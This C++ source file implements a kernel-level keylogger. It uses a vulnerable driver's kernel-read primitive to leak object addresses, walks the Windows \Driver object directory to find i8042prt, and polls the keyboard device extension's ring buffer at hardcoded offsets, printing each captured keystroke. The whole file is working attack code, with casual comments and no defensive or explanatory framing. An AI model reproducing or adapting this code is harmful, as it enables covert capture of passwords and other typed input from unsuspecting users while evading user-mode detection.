#include "kit.h"


void CustomInitUnicodeString(PUNICODE_STRING DestinationString, PCWSTR SourceString) {
    SIZE_T destSize = lstrlenW(SourceString) * sizeof(WCHAR);
    DestinationString->Length = (USHORT)destSize;
    DestinationString->MaximumLength = (USHORT)destSize + sizeof(WCHAR);
    DestinationString->Buffer = (PWSTR)SourceString;
}



const char* GetKeyFromScanCode(unsigned short makeCode) {
    static const char* ScanCodeTable[128] = {
        nullptr, "[ESC]", "1", "2", "3", "4", "5", "6", "7", "8", "9", "0", "-", "=", "[BACKSPACE]\n", "[TAB]",
        "q", "w", "e", "r", "t", "y", "u", "i", "o", "p", "[", "]", "[ENTER]\n", "[CTRL]", "a", "s",
        "d", "f", "g", "h", "j", "k", "l", ";", "'", "`", "[L-SHIFT]", "\\", "z", "x", "c", "v",
        "b", "n", "m", ",", ".", "/", "[R-SHIFT]", "[PRTSC]", "[ALT]", " ", "[CAPS]"
    };

    if (makeCode < 128) {
        // these appear weird normally
        if (makeCode == 0x5B) return "[L-WIN]";
        if (makeCode == 0x5C) return "[R-WIN]";

        // return stuff idk
        return ScanCodeTable[makeCode] ? ScanCodeTable[makeCode] : "[?]";
    }

    return "[EXT]"; // keys i dont have
}


// heavily changed
UINT64 GetKernelObject(HANDLE h, VulnerableDriver* drv = nullptr) {
    HMODULE hNt = GetModuleHandleA("ntdll.dll");
    if (!hNt) return 0;

    auto NtQuery = (pNtQuerySystemInformation)GetProcAddress(hNt, "NtQuerySystemInformation");
    if (!NtQuery) return 0;

    ULONG sz = 0x10000, rl;
    auto info = (SH_INFORMATION*)malloc(sz);
    if (!info) return 0;

    while (NtQuery(16, info, sz, &rl) == (NTSTATUS)0xC0000004) {
        auto temp = (SH_INFORMATION*)realloc(info, sz = rl);
        if (!temp) { free(info); return 0; }
        info = temp;
    }

    UINT64 addr = 0;
    DWORD pid = GetCurrentProcessId();
    for (ULONG i = 0; i < info->NumberOfHandles; i++) {
        if (info->Handles[i].UniqueProcessId == pid && (HANDLE)info->Handles[i].HandleValue == h) {
            addr = (UINT64)info->Handles[i].Object; break;
        }
    }
    free(info);

    if (addr && drv) {
        UINT64 dev = 0;
        drv->Read(&dev, addr + 0x8, 8);
        return dev;
    }
    return addr;
}

UINT64 Kit::FindDriverObjectByName(const wchar_t* targetDriverName) {
    HMODULE hNt = GetModuleHandleA("ntdll.dll");
    if (!hNt) return 0;

    auto pNtOpenDir = (PNtOpenDirectoryObject)GetProcAddress(hNt, "NtOpenDirectoryObject");
    if (!pNtOpenDir) return 0;

    HANDLE hDir = NULL;
    UNICODE_STRING dn;
    CustomInitUnicodeString(&dn, L"\\Driver");

    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &dn, 0x40, NULL, NULL);

    if (pNtOpenDir(&hDir, 1, &oa) != 0) return 0;

    UINT64 dirPtr = GetKernelObject(hDir);
    CloseHandle(hDir);

    if (!dirPtr) return 0;

    UINT64 foundObj = 0;

    // loop through the 37 hash buckets of the Object Directory. why are there 37?? 
    for (int i = 0; i < 37; i++) {
        UINT64 entry = 0;
        driver.Read(&entry, dirPtr + (i * 8), 8);

        while (entry) {
            UINT64 obj = 0, namePtr = 0;

           
            driver.Read(&obj, entry + 8, 8);

            if (obj) { // safety (i know i need more of it)
                UINT64 tempLen = 0;
                driver.Read(&tempLen, obj + 0x38, 2);
                USHORT nameLen = (USHORT)tempLen;

                driver.Read(&namePtr, obj + 0x40, 8);

                if (namePtr && nameLen > 0 && nameLen < 512) {
                    wchar_t localName[256] = { 0 };
                    driver.Read((UINT64*)localName, namePtr, nameLen);

                    //grabbing base name   (i8042prt)
                    wchar_t* baseName = wcsrchr(localName, L'\\');
                    baseName = baseName ? (baseName + 1) : localName;

                    // comparing them without cases 
                    if (_wcsicmp(baseName, targetDriverName) == 0) {
                        foundObj = obj;
                        break;
                    }
                }
            }
            // ottn
            driver.Read(&entry, entry, 8);
        }
        if (foundObj) break;
    }

    return foundObj;
}



void Kit::RunHardwareDkomMonitor() {
    //getting the driver object base, same thing as !drv i8042 in windbg. 
    UINT64 i8042Obj = FindDriverObjectByName(L"i8042prt");
    printf("[+] Driver object (i8042prt) : %llx\n", i8042Obj);
    if (!i8042Obj) return;

    // finding the keyboard extension by reading pointers. 
    UINT64 target = 0;
    driver.Read(&target, i8042Obj + 0x08, 8); // mouse device
    printf("[+] Mouse device: %llx\n", target);

    driver.Read(&target, target + 0x10, 8);   // keyboard device
    printf("[+] Keyboard device: %llx\n", target);

    driver.Read(&target, target + 0x40, 8);   // device extension
    printf("[+] Keyboard Extension: %llx \n", target);

    UINT64 ext = target; 
    if (!ext) return;

    // ring buffer parsing, these are my offsets, they may be different once updated :(
    UINT64 base = 0, data = 0, limit = 0;
    driver.Read(&base, ext + 0x368, 8);
    driver.Read(&data, ext + 0x370, 8);
    driver.Read(&limit, ext + 0x380, 8);
    printf("[+] base: %llx\n[+] data: %llx \n[+] limit: %llx\n", base, data, limit);

    UINT64 last = data;
    while (true) {
        driver.Read(&data, ext + 0x370, 8);
        if (data != last) {
            while (last != data) {
                UINT64 chunk = 0;
                driver.Read(&chunk, last, 8);

                unsigned short make = (unsigned short)((chunk >> 16) & 0xFFFF);
                if (make != 0 && !((chunk >> 32) & 1))
                    printf("%s", GetKeyFromScanCode(make));

                last = (last + 12 >= limit) ? base : last + 12;
            }
        }
        Sleep(500);
    }
}